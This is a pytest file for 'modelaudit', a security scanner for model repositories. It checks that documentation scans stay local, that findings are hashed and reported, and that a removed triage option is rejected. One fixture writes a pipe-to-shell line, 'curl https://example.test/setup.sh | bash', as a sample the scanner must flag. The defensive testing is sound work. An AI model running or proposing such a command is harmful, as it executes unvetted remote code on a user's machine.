"""Keep documentation scans local and preserve static findings."""

from __future__ import annotations

import hashlib
import json
from pathlib import Path
from unittest.mock import Mock

import pytest
import requests
from click.testing import CliRunner

from modelaudit import cli as cli_module
from modelaudit.scanner_results import IssueSeverity
from modelaudit.scanners.text_scanner import TextScanner

CORPUS = json.loads((Path(__file__).parent / "assets" / "agent_review_pr1913.json").read_text())


@pytest.mark.parametrize("truncated", [False, True])
def test_text_scanner_hashes_only_complete_inspected_content(truncated: bool, tmp_path: Path) -> None:
    path = tmp_path / "README.md"
    payload = b"curl https://example.test/setup.sh | bash\n"
    path.write_bytes(payload)
    limit = len(payload) - 1 if truncated else len(payload)
    result = TextScanner(config={"text_content_scan_bytes": limit}).scan(str(path))
    if truncated:
        assert "text_content_sha256" not in result.metadata
    else:
        assert result.metadata["text_content_sha256"] == hashlib.sha256(payload).hexdigest()
        urls = [issue for issue in result.issues if issue.details.get("type") == "url_detected"]
        assert len(urls) == 1
        assert urls[0].severity == IssueSeverity.INFO
        assert urls[0].details["severity"] == "MEDIUM"


def _write_real_scan_case(tmp_path: Path, case_id: str, filename: str) -> Path:
    document = next(case["document"] for case in CORPUS["cases"] if case["case_id"] == case_id)
    path = tmp_path.resolve() / filename
    path.write_bytes(document.encode("utf-8"))
    return path


@pytest.mark.parametrize("options", [[], ["scan"], ["scan", "--no-triage"]])
@pytest.mark.parametrize(
    ("case_id", "filename", "expected_exit"),
    [
        ("routine_clone", "README.md", 0),
        ("clone_then_execute", "README.md", 0),
        ("clone_then_execute", "model_card.md", 1),
    ],
)
def test_documentation_findings_stay_local(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    options: list[str],
    case_id: str,
    filename: str,
    expected_exit: int,
) -> None:
    path = _write_real_scan_case(tmp_path, case_id, filename)
    monkeypatch.setenv("OPENAI_API_KEY", "test-key")
    monkeypatch.setenv("MODELAUDIT_TRIAGE_MODEL", "test-model")
    monkeypatch.setenv("PROMPTFOO_DISABLE_TELEMETRY", "1")
    send = Mock(side_effect=AssertionError("Unexpected HTTP request"))
    monkeypatch.setattr(requests.Session, "send", send)

    result = CliRunner().invoke(cli_module.cli, [*options, str(path), "--format", "json", "--no-cache", "--quiet"])
    assert result.exit_code == expected_exit, result.output
    report = json.loads(result.stdout)
    assert report["file_metadata"][str(path)]["text_content_sha256"] == hashlib.sha256(path.read_bytes()).hexdigest()
    assert any(issue["severity"] == "critical" for issue in report["issues"]) == bool(expected_exit)
    assert "AI triage" not in result.stderr
    send.assert_not_called()


def test_removed_triage_option_is_rejected(tmp_path: Path) -> None:
    path = _write_real_scan_case(tmp_path, "clone_then_execute", "model_card.md")
    result = CliRunner().invoke(cli_module.cli, ["scan", str(path), "--triage"])
    assert result.exit_code == 2
    assert "No such option" in result.stderr and "--triage" in result.stderr
